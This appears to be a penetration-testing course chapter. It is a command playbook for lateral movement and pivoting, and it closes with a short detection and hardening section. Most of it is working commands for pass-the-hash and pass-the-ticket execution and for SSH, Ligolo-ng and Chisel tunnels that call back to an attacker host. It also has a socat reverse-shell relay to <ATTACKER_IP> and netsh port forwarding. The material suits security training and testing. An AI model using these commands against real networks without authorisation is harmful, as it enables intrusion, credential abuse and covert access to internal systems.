---
title: "Lateral Movement, Pivoting, Tunneling & Port Forwarding"
description: "Complete network traversal and lateral movement playbook: PtH, PtT, Pass-the-Certificate (PKINIT), SSH forwarding, Ligolo-ng, Chisel, Sshuttle, Socat, netsh portproxy, double pivoting, covert DNS/ICMP tunnels, detection, and hardening."
chapter: 8
phase: "Lateral Movement"
difficulty: "intermediate"
order: 8
tags: ["pivoting", "tunneling", "ligolo-ng", "chisel", "ssh", "pth", "ptt", "lateral-movement"]
relatedLinks:
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
  - label: "Active Directory Under the Hood"
    href: "/blog/active-directory-domain-authentication/"
---

## Mental Model

Enterprise networks segment **DMZs, workstations, internal server VLANs, and Tier 0 management networks**. **Lateral movement** answers *how you authenticate* to the next host; **pivoting** answers *how you route packets* through dual-homed compromised hosts to reach subnets that your operator host cannot reach directly.

```text
Operator Box ──[ Tunnel / SOCKS / TUN ]──> Pivot Host (Dual-Homed) ──> Internal Subnet (172.16.x.0/24)
```

---

## 1. Lateral Movement Without Plaintext Passwords

### Pass-the-Hash (PtH — NTLM)

NTLM never sends the plaintext password across the wire; challenge-response proves knowledge of the **NT hash**. Having the NT hash grants full NTLM authentication wherever signing/restrictions allow.

```bash
# Command execution via SMB / WMI / WinRM / Task Scheduler
nxc smb <TARGET_IP> -u Administrator -H <NT_HASH> -x "whoami"
impacket-psexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>   # Drops service binary (loud!)
impacket-smbexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>  # Semi-interactive, no binary drop
impacket-wmiexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP>  # Uses WMI (quieter than psexec)
impacket-atexec -hashes :<NT_HASH> <DOMAIN>/Administrator@<TARGET_IP> "whoami"  # Scheduled Task (one-shot)
evil-winrm -i <TARGET_IP> -u Administrator -H <NT_HASH>

# RDP via Restricted Admin Mode (requires DisableRestrictedAdmin = 0 on target)
xfreerdp3 /v:<TARGET_IP> /u:Administrator /pth:<NT_HASH> /d:<DOMAIN>
```

### Pass-the-Ticket (PtT — Kerberos)

Inject a stolen `.kirbi` (Windows/Rubeus) or `.ccache` (Linux/Impacket) Kerberos ticket directly into the session. **Always use FQDNs matching the SPN—never raw IPs.**

```bash
# Linux: convert .kirbi <-> .ccache and authenticate with Kerberos (-k -no-pass)
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=$(pwd)/ticket.ccache
impacket-wmiexec -k -no-pass <DOMAIN>/<USER>@<TARGET_FQDN>
evil-winrm -i <TARGET_FQDN> -r <DOMAIN>
```

```cmd
# Windows: inject ticket into current logon session
Rubeus.exe ptt /ticket:ticket.kirbi
klist
dir \\<DC_FQDN>\C$
```

### Pass-the-Certificate (PKINIT / UnPAC-the-Hash)

When a `.pfx` certificate is obtained (AD CS ESC1–ESC8 or machine cert store), request a TGT via **PKINIT** and recover the NT hash automatically:

```bash
certipy-ad auth -pfx user.pfx -dc-ip <DC_IP>
```

---

## 2. Pivoting Tool Comparison

| Tool | Transport | Speed & UX | Best Scenario |
|---|---|---|---|
| **`ligolo-ng`** | Virtual TUN + TLS | **Fastest, no `proxychains` needed** | Default modern choice for multi-subnet labs & engagements |
| **SSH (`-L`/`-R`/`-D`)** | SSH | Very fast, native | When SSH access exists on Linux/Windows pivot |
| **`chisel`** | HTTP/WebSocket | Fast, firewall-friendly | When only HTTP/HTTPS egress is permitted |
| **`sshuttle`** | SSH + transparent proxy | Easy, auto-routes subnets | Linux-to-Linux transparent subnet routing |
| **`socat`** | Raw TCP/UDP relay | Minimal | Quick single-port or reverse-shell relay |
| **`netsh` / `plink.exe`** | Built-in Windows / SSH | Zero drop (`netsh`) | Windows pivot without uploading third-party tools |

---

## 3. SSH Port Forwarding & Dynamic SOCKS5

```bash
# Local Forward (-L): map internal 127.0.0.1:8888 to your local 127.0.0.1:8888
ssh -L 8888:127.0.0.1:8888 user@<PIVOT_IP>

# Remote / Reverse Forward (-R): expose a port from target network back to your box
ssh -R 9000:127.0.0.1:8000 user@<ATTACKER_IP>

# Dynamic SOCKS5 Proxy (-D): route any TCP tool through proxychains4
ssh -D 1080 -N -f user@<PIVOT_IP>
# Ensure /etc/proxychains4.conf ends with: socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn -p 445,3389,5985 <INTERNAL_IP>
```

> **Note:** Always pass **`-sT`** (TCP Connect) and **`-Pn`** (skip ping) through SOCKS5—raw SYN packets (`-sS`) and ICMP pings cannot traverse SOCKS proxies.

---

## 4. Ligolo-ng (Native TUN Routing — Recommended)

Unlike SOCKS proxies, **Ligolo-ng** creates a virtual kernel TUN interface (`ligolo`), allowing `nmap`, `nxc`, `bloodhound`, and `evil-winrm` to run **natively** against internal CIDRs with zero `proxychains` overhead.

```bash
# Attacker: create TUN device & start TLS proxy server
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# Pivot target (Linux/Windows): connect agent back to attacker
./agent -connect <ATTACKER_IP>:11601 -ignore-cert

# Inside Ligolo proxy console:
ligolo-ng » session          # Select connected agent
ligolo-ng » ifconfig         # Inspect pivot's internal interfaces & subnets
ligolo-ng » start            # Start tunnel

# Attacker (new terminal): route internal CIDR through ligolo TUN
sudo ip route add 172.16.5.0/24 dev ligolo

# Reverse listener inside Ligolo (catch reverse shells from internal subnet!)
ligolo-ng » listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```

---

## 5. Chisel, Double Pivoting, `netsh`, `socat` & Covert Tunnels

### Chisel (Reverse SOCKS5 over HTTP/WebSocket)

```bash
# Attacker: start reverse server
./chisel server --reverse -p 8000

# Pivot target: connect back & expose SOCKS5 on attacker 127.0.0.1:1080
./chisel client <ATTACKER_IP>:8000 R:socks

# Single-port reverse forward over Chisel
./chisel client <ATTACKER_IP>:8000 R:9090:172.16.5.10:8080
```

### Double Pivoting (`Attacker -> Pivot A -> Pivot B -> Internal`)

```text
Attacker ──> Pivot A (10.10.x.x) ──> Pivot B (172.16.1.x) ──> Target (172.16.2.x)
```

In Ligolo-ng, add a listener on Pivot A (`listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp`), point Pivot B's agent at `Pivot_A_IP:11601`, switch sessions, and add `sudo ip route add 172.16.2.0/24 dev ligolo`.

### Windows Built-In `netsh` Port Forwarding & `socat` Relay

```cmd
# Requires Admin on Windows pivot
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.5.10
netsh interface portproxy show all
# Cleanup:
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

```bash
# Lightweight TCP relay with socat
socat TCP4-LISTEN:8443,fork TCP4:<ATTACKER_IP>:4444
```

### Restrictive Egress: DNS & ICMP Tunneling

When all TCP egress is blocked, DNS (`dnscat2` / `iodine` over UDP `53`) or ICMP (`ptunnel-ng`) provide low-bandwidth fallback channels—at the cost of elevated DNS query-length/entropy anomalies.

---

## 6. Detection, Hardening & References

- **Event ID `4624` (`Logon Type 3` / `9`) & `4672`:** Monitor cross-workstation admin logons and abnormal `NtLmSsp` activity.
- **PortProxy Registry Key:** Alert on modifications to `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4`.
- **Hardening:** Deploy **LAPS** (unique local admin passwords), **Protected Users** security group, **Tier 0/1/2** admin separation, and host firewalls blocking workstation-to-workstation SMB/WinRM/RDP.

- Ligolo-ng — [Official Documentation](https://docs.ligolo.ng/)
- MITRE ATT&CK — [T1550: Use Alternate Authentication Material](https://attack.mitre.org/techniques/T1550/) & [T1572: Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
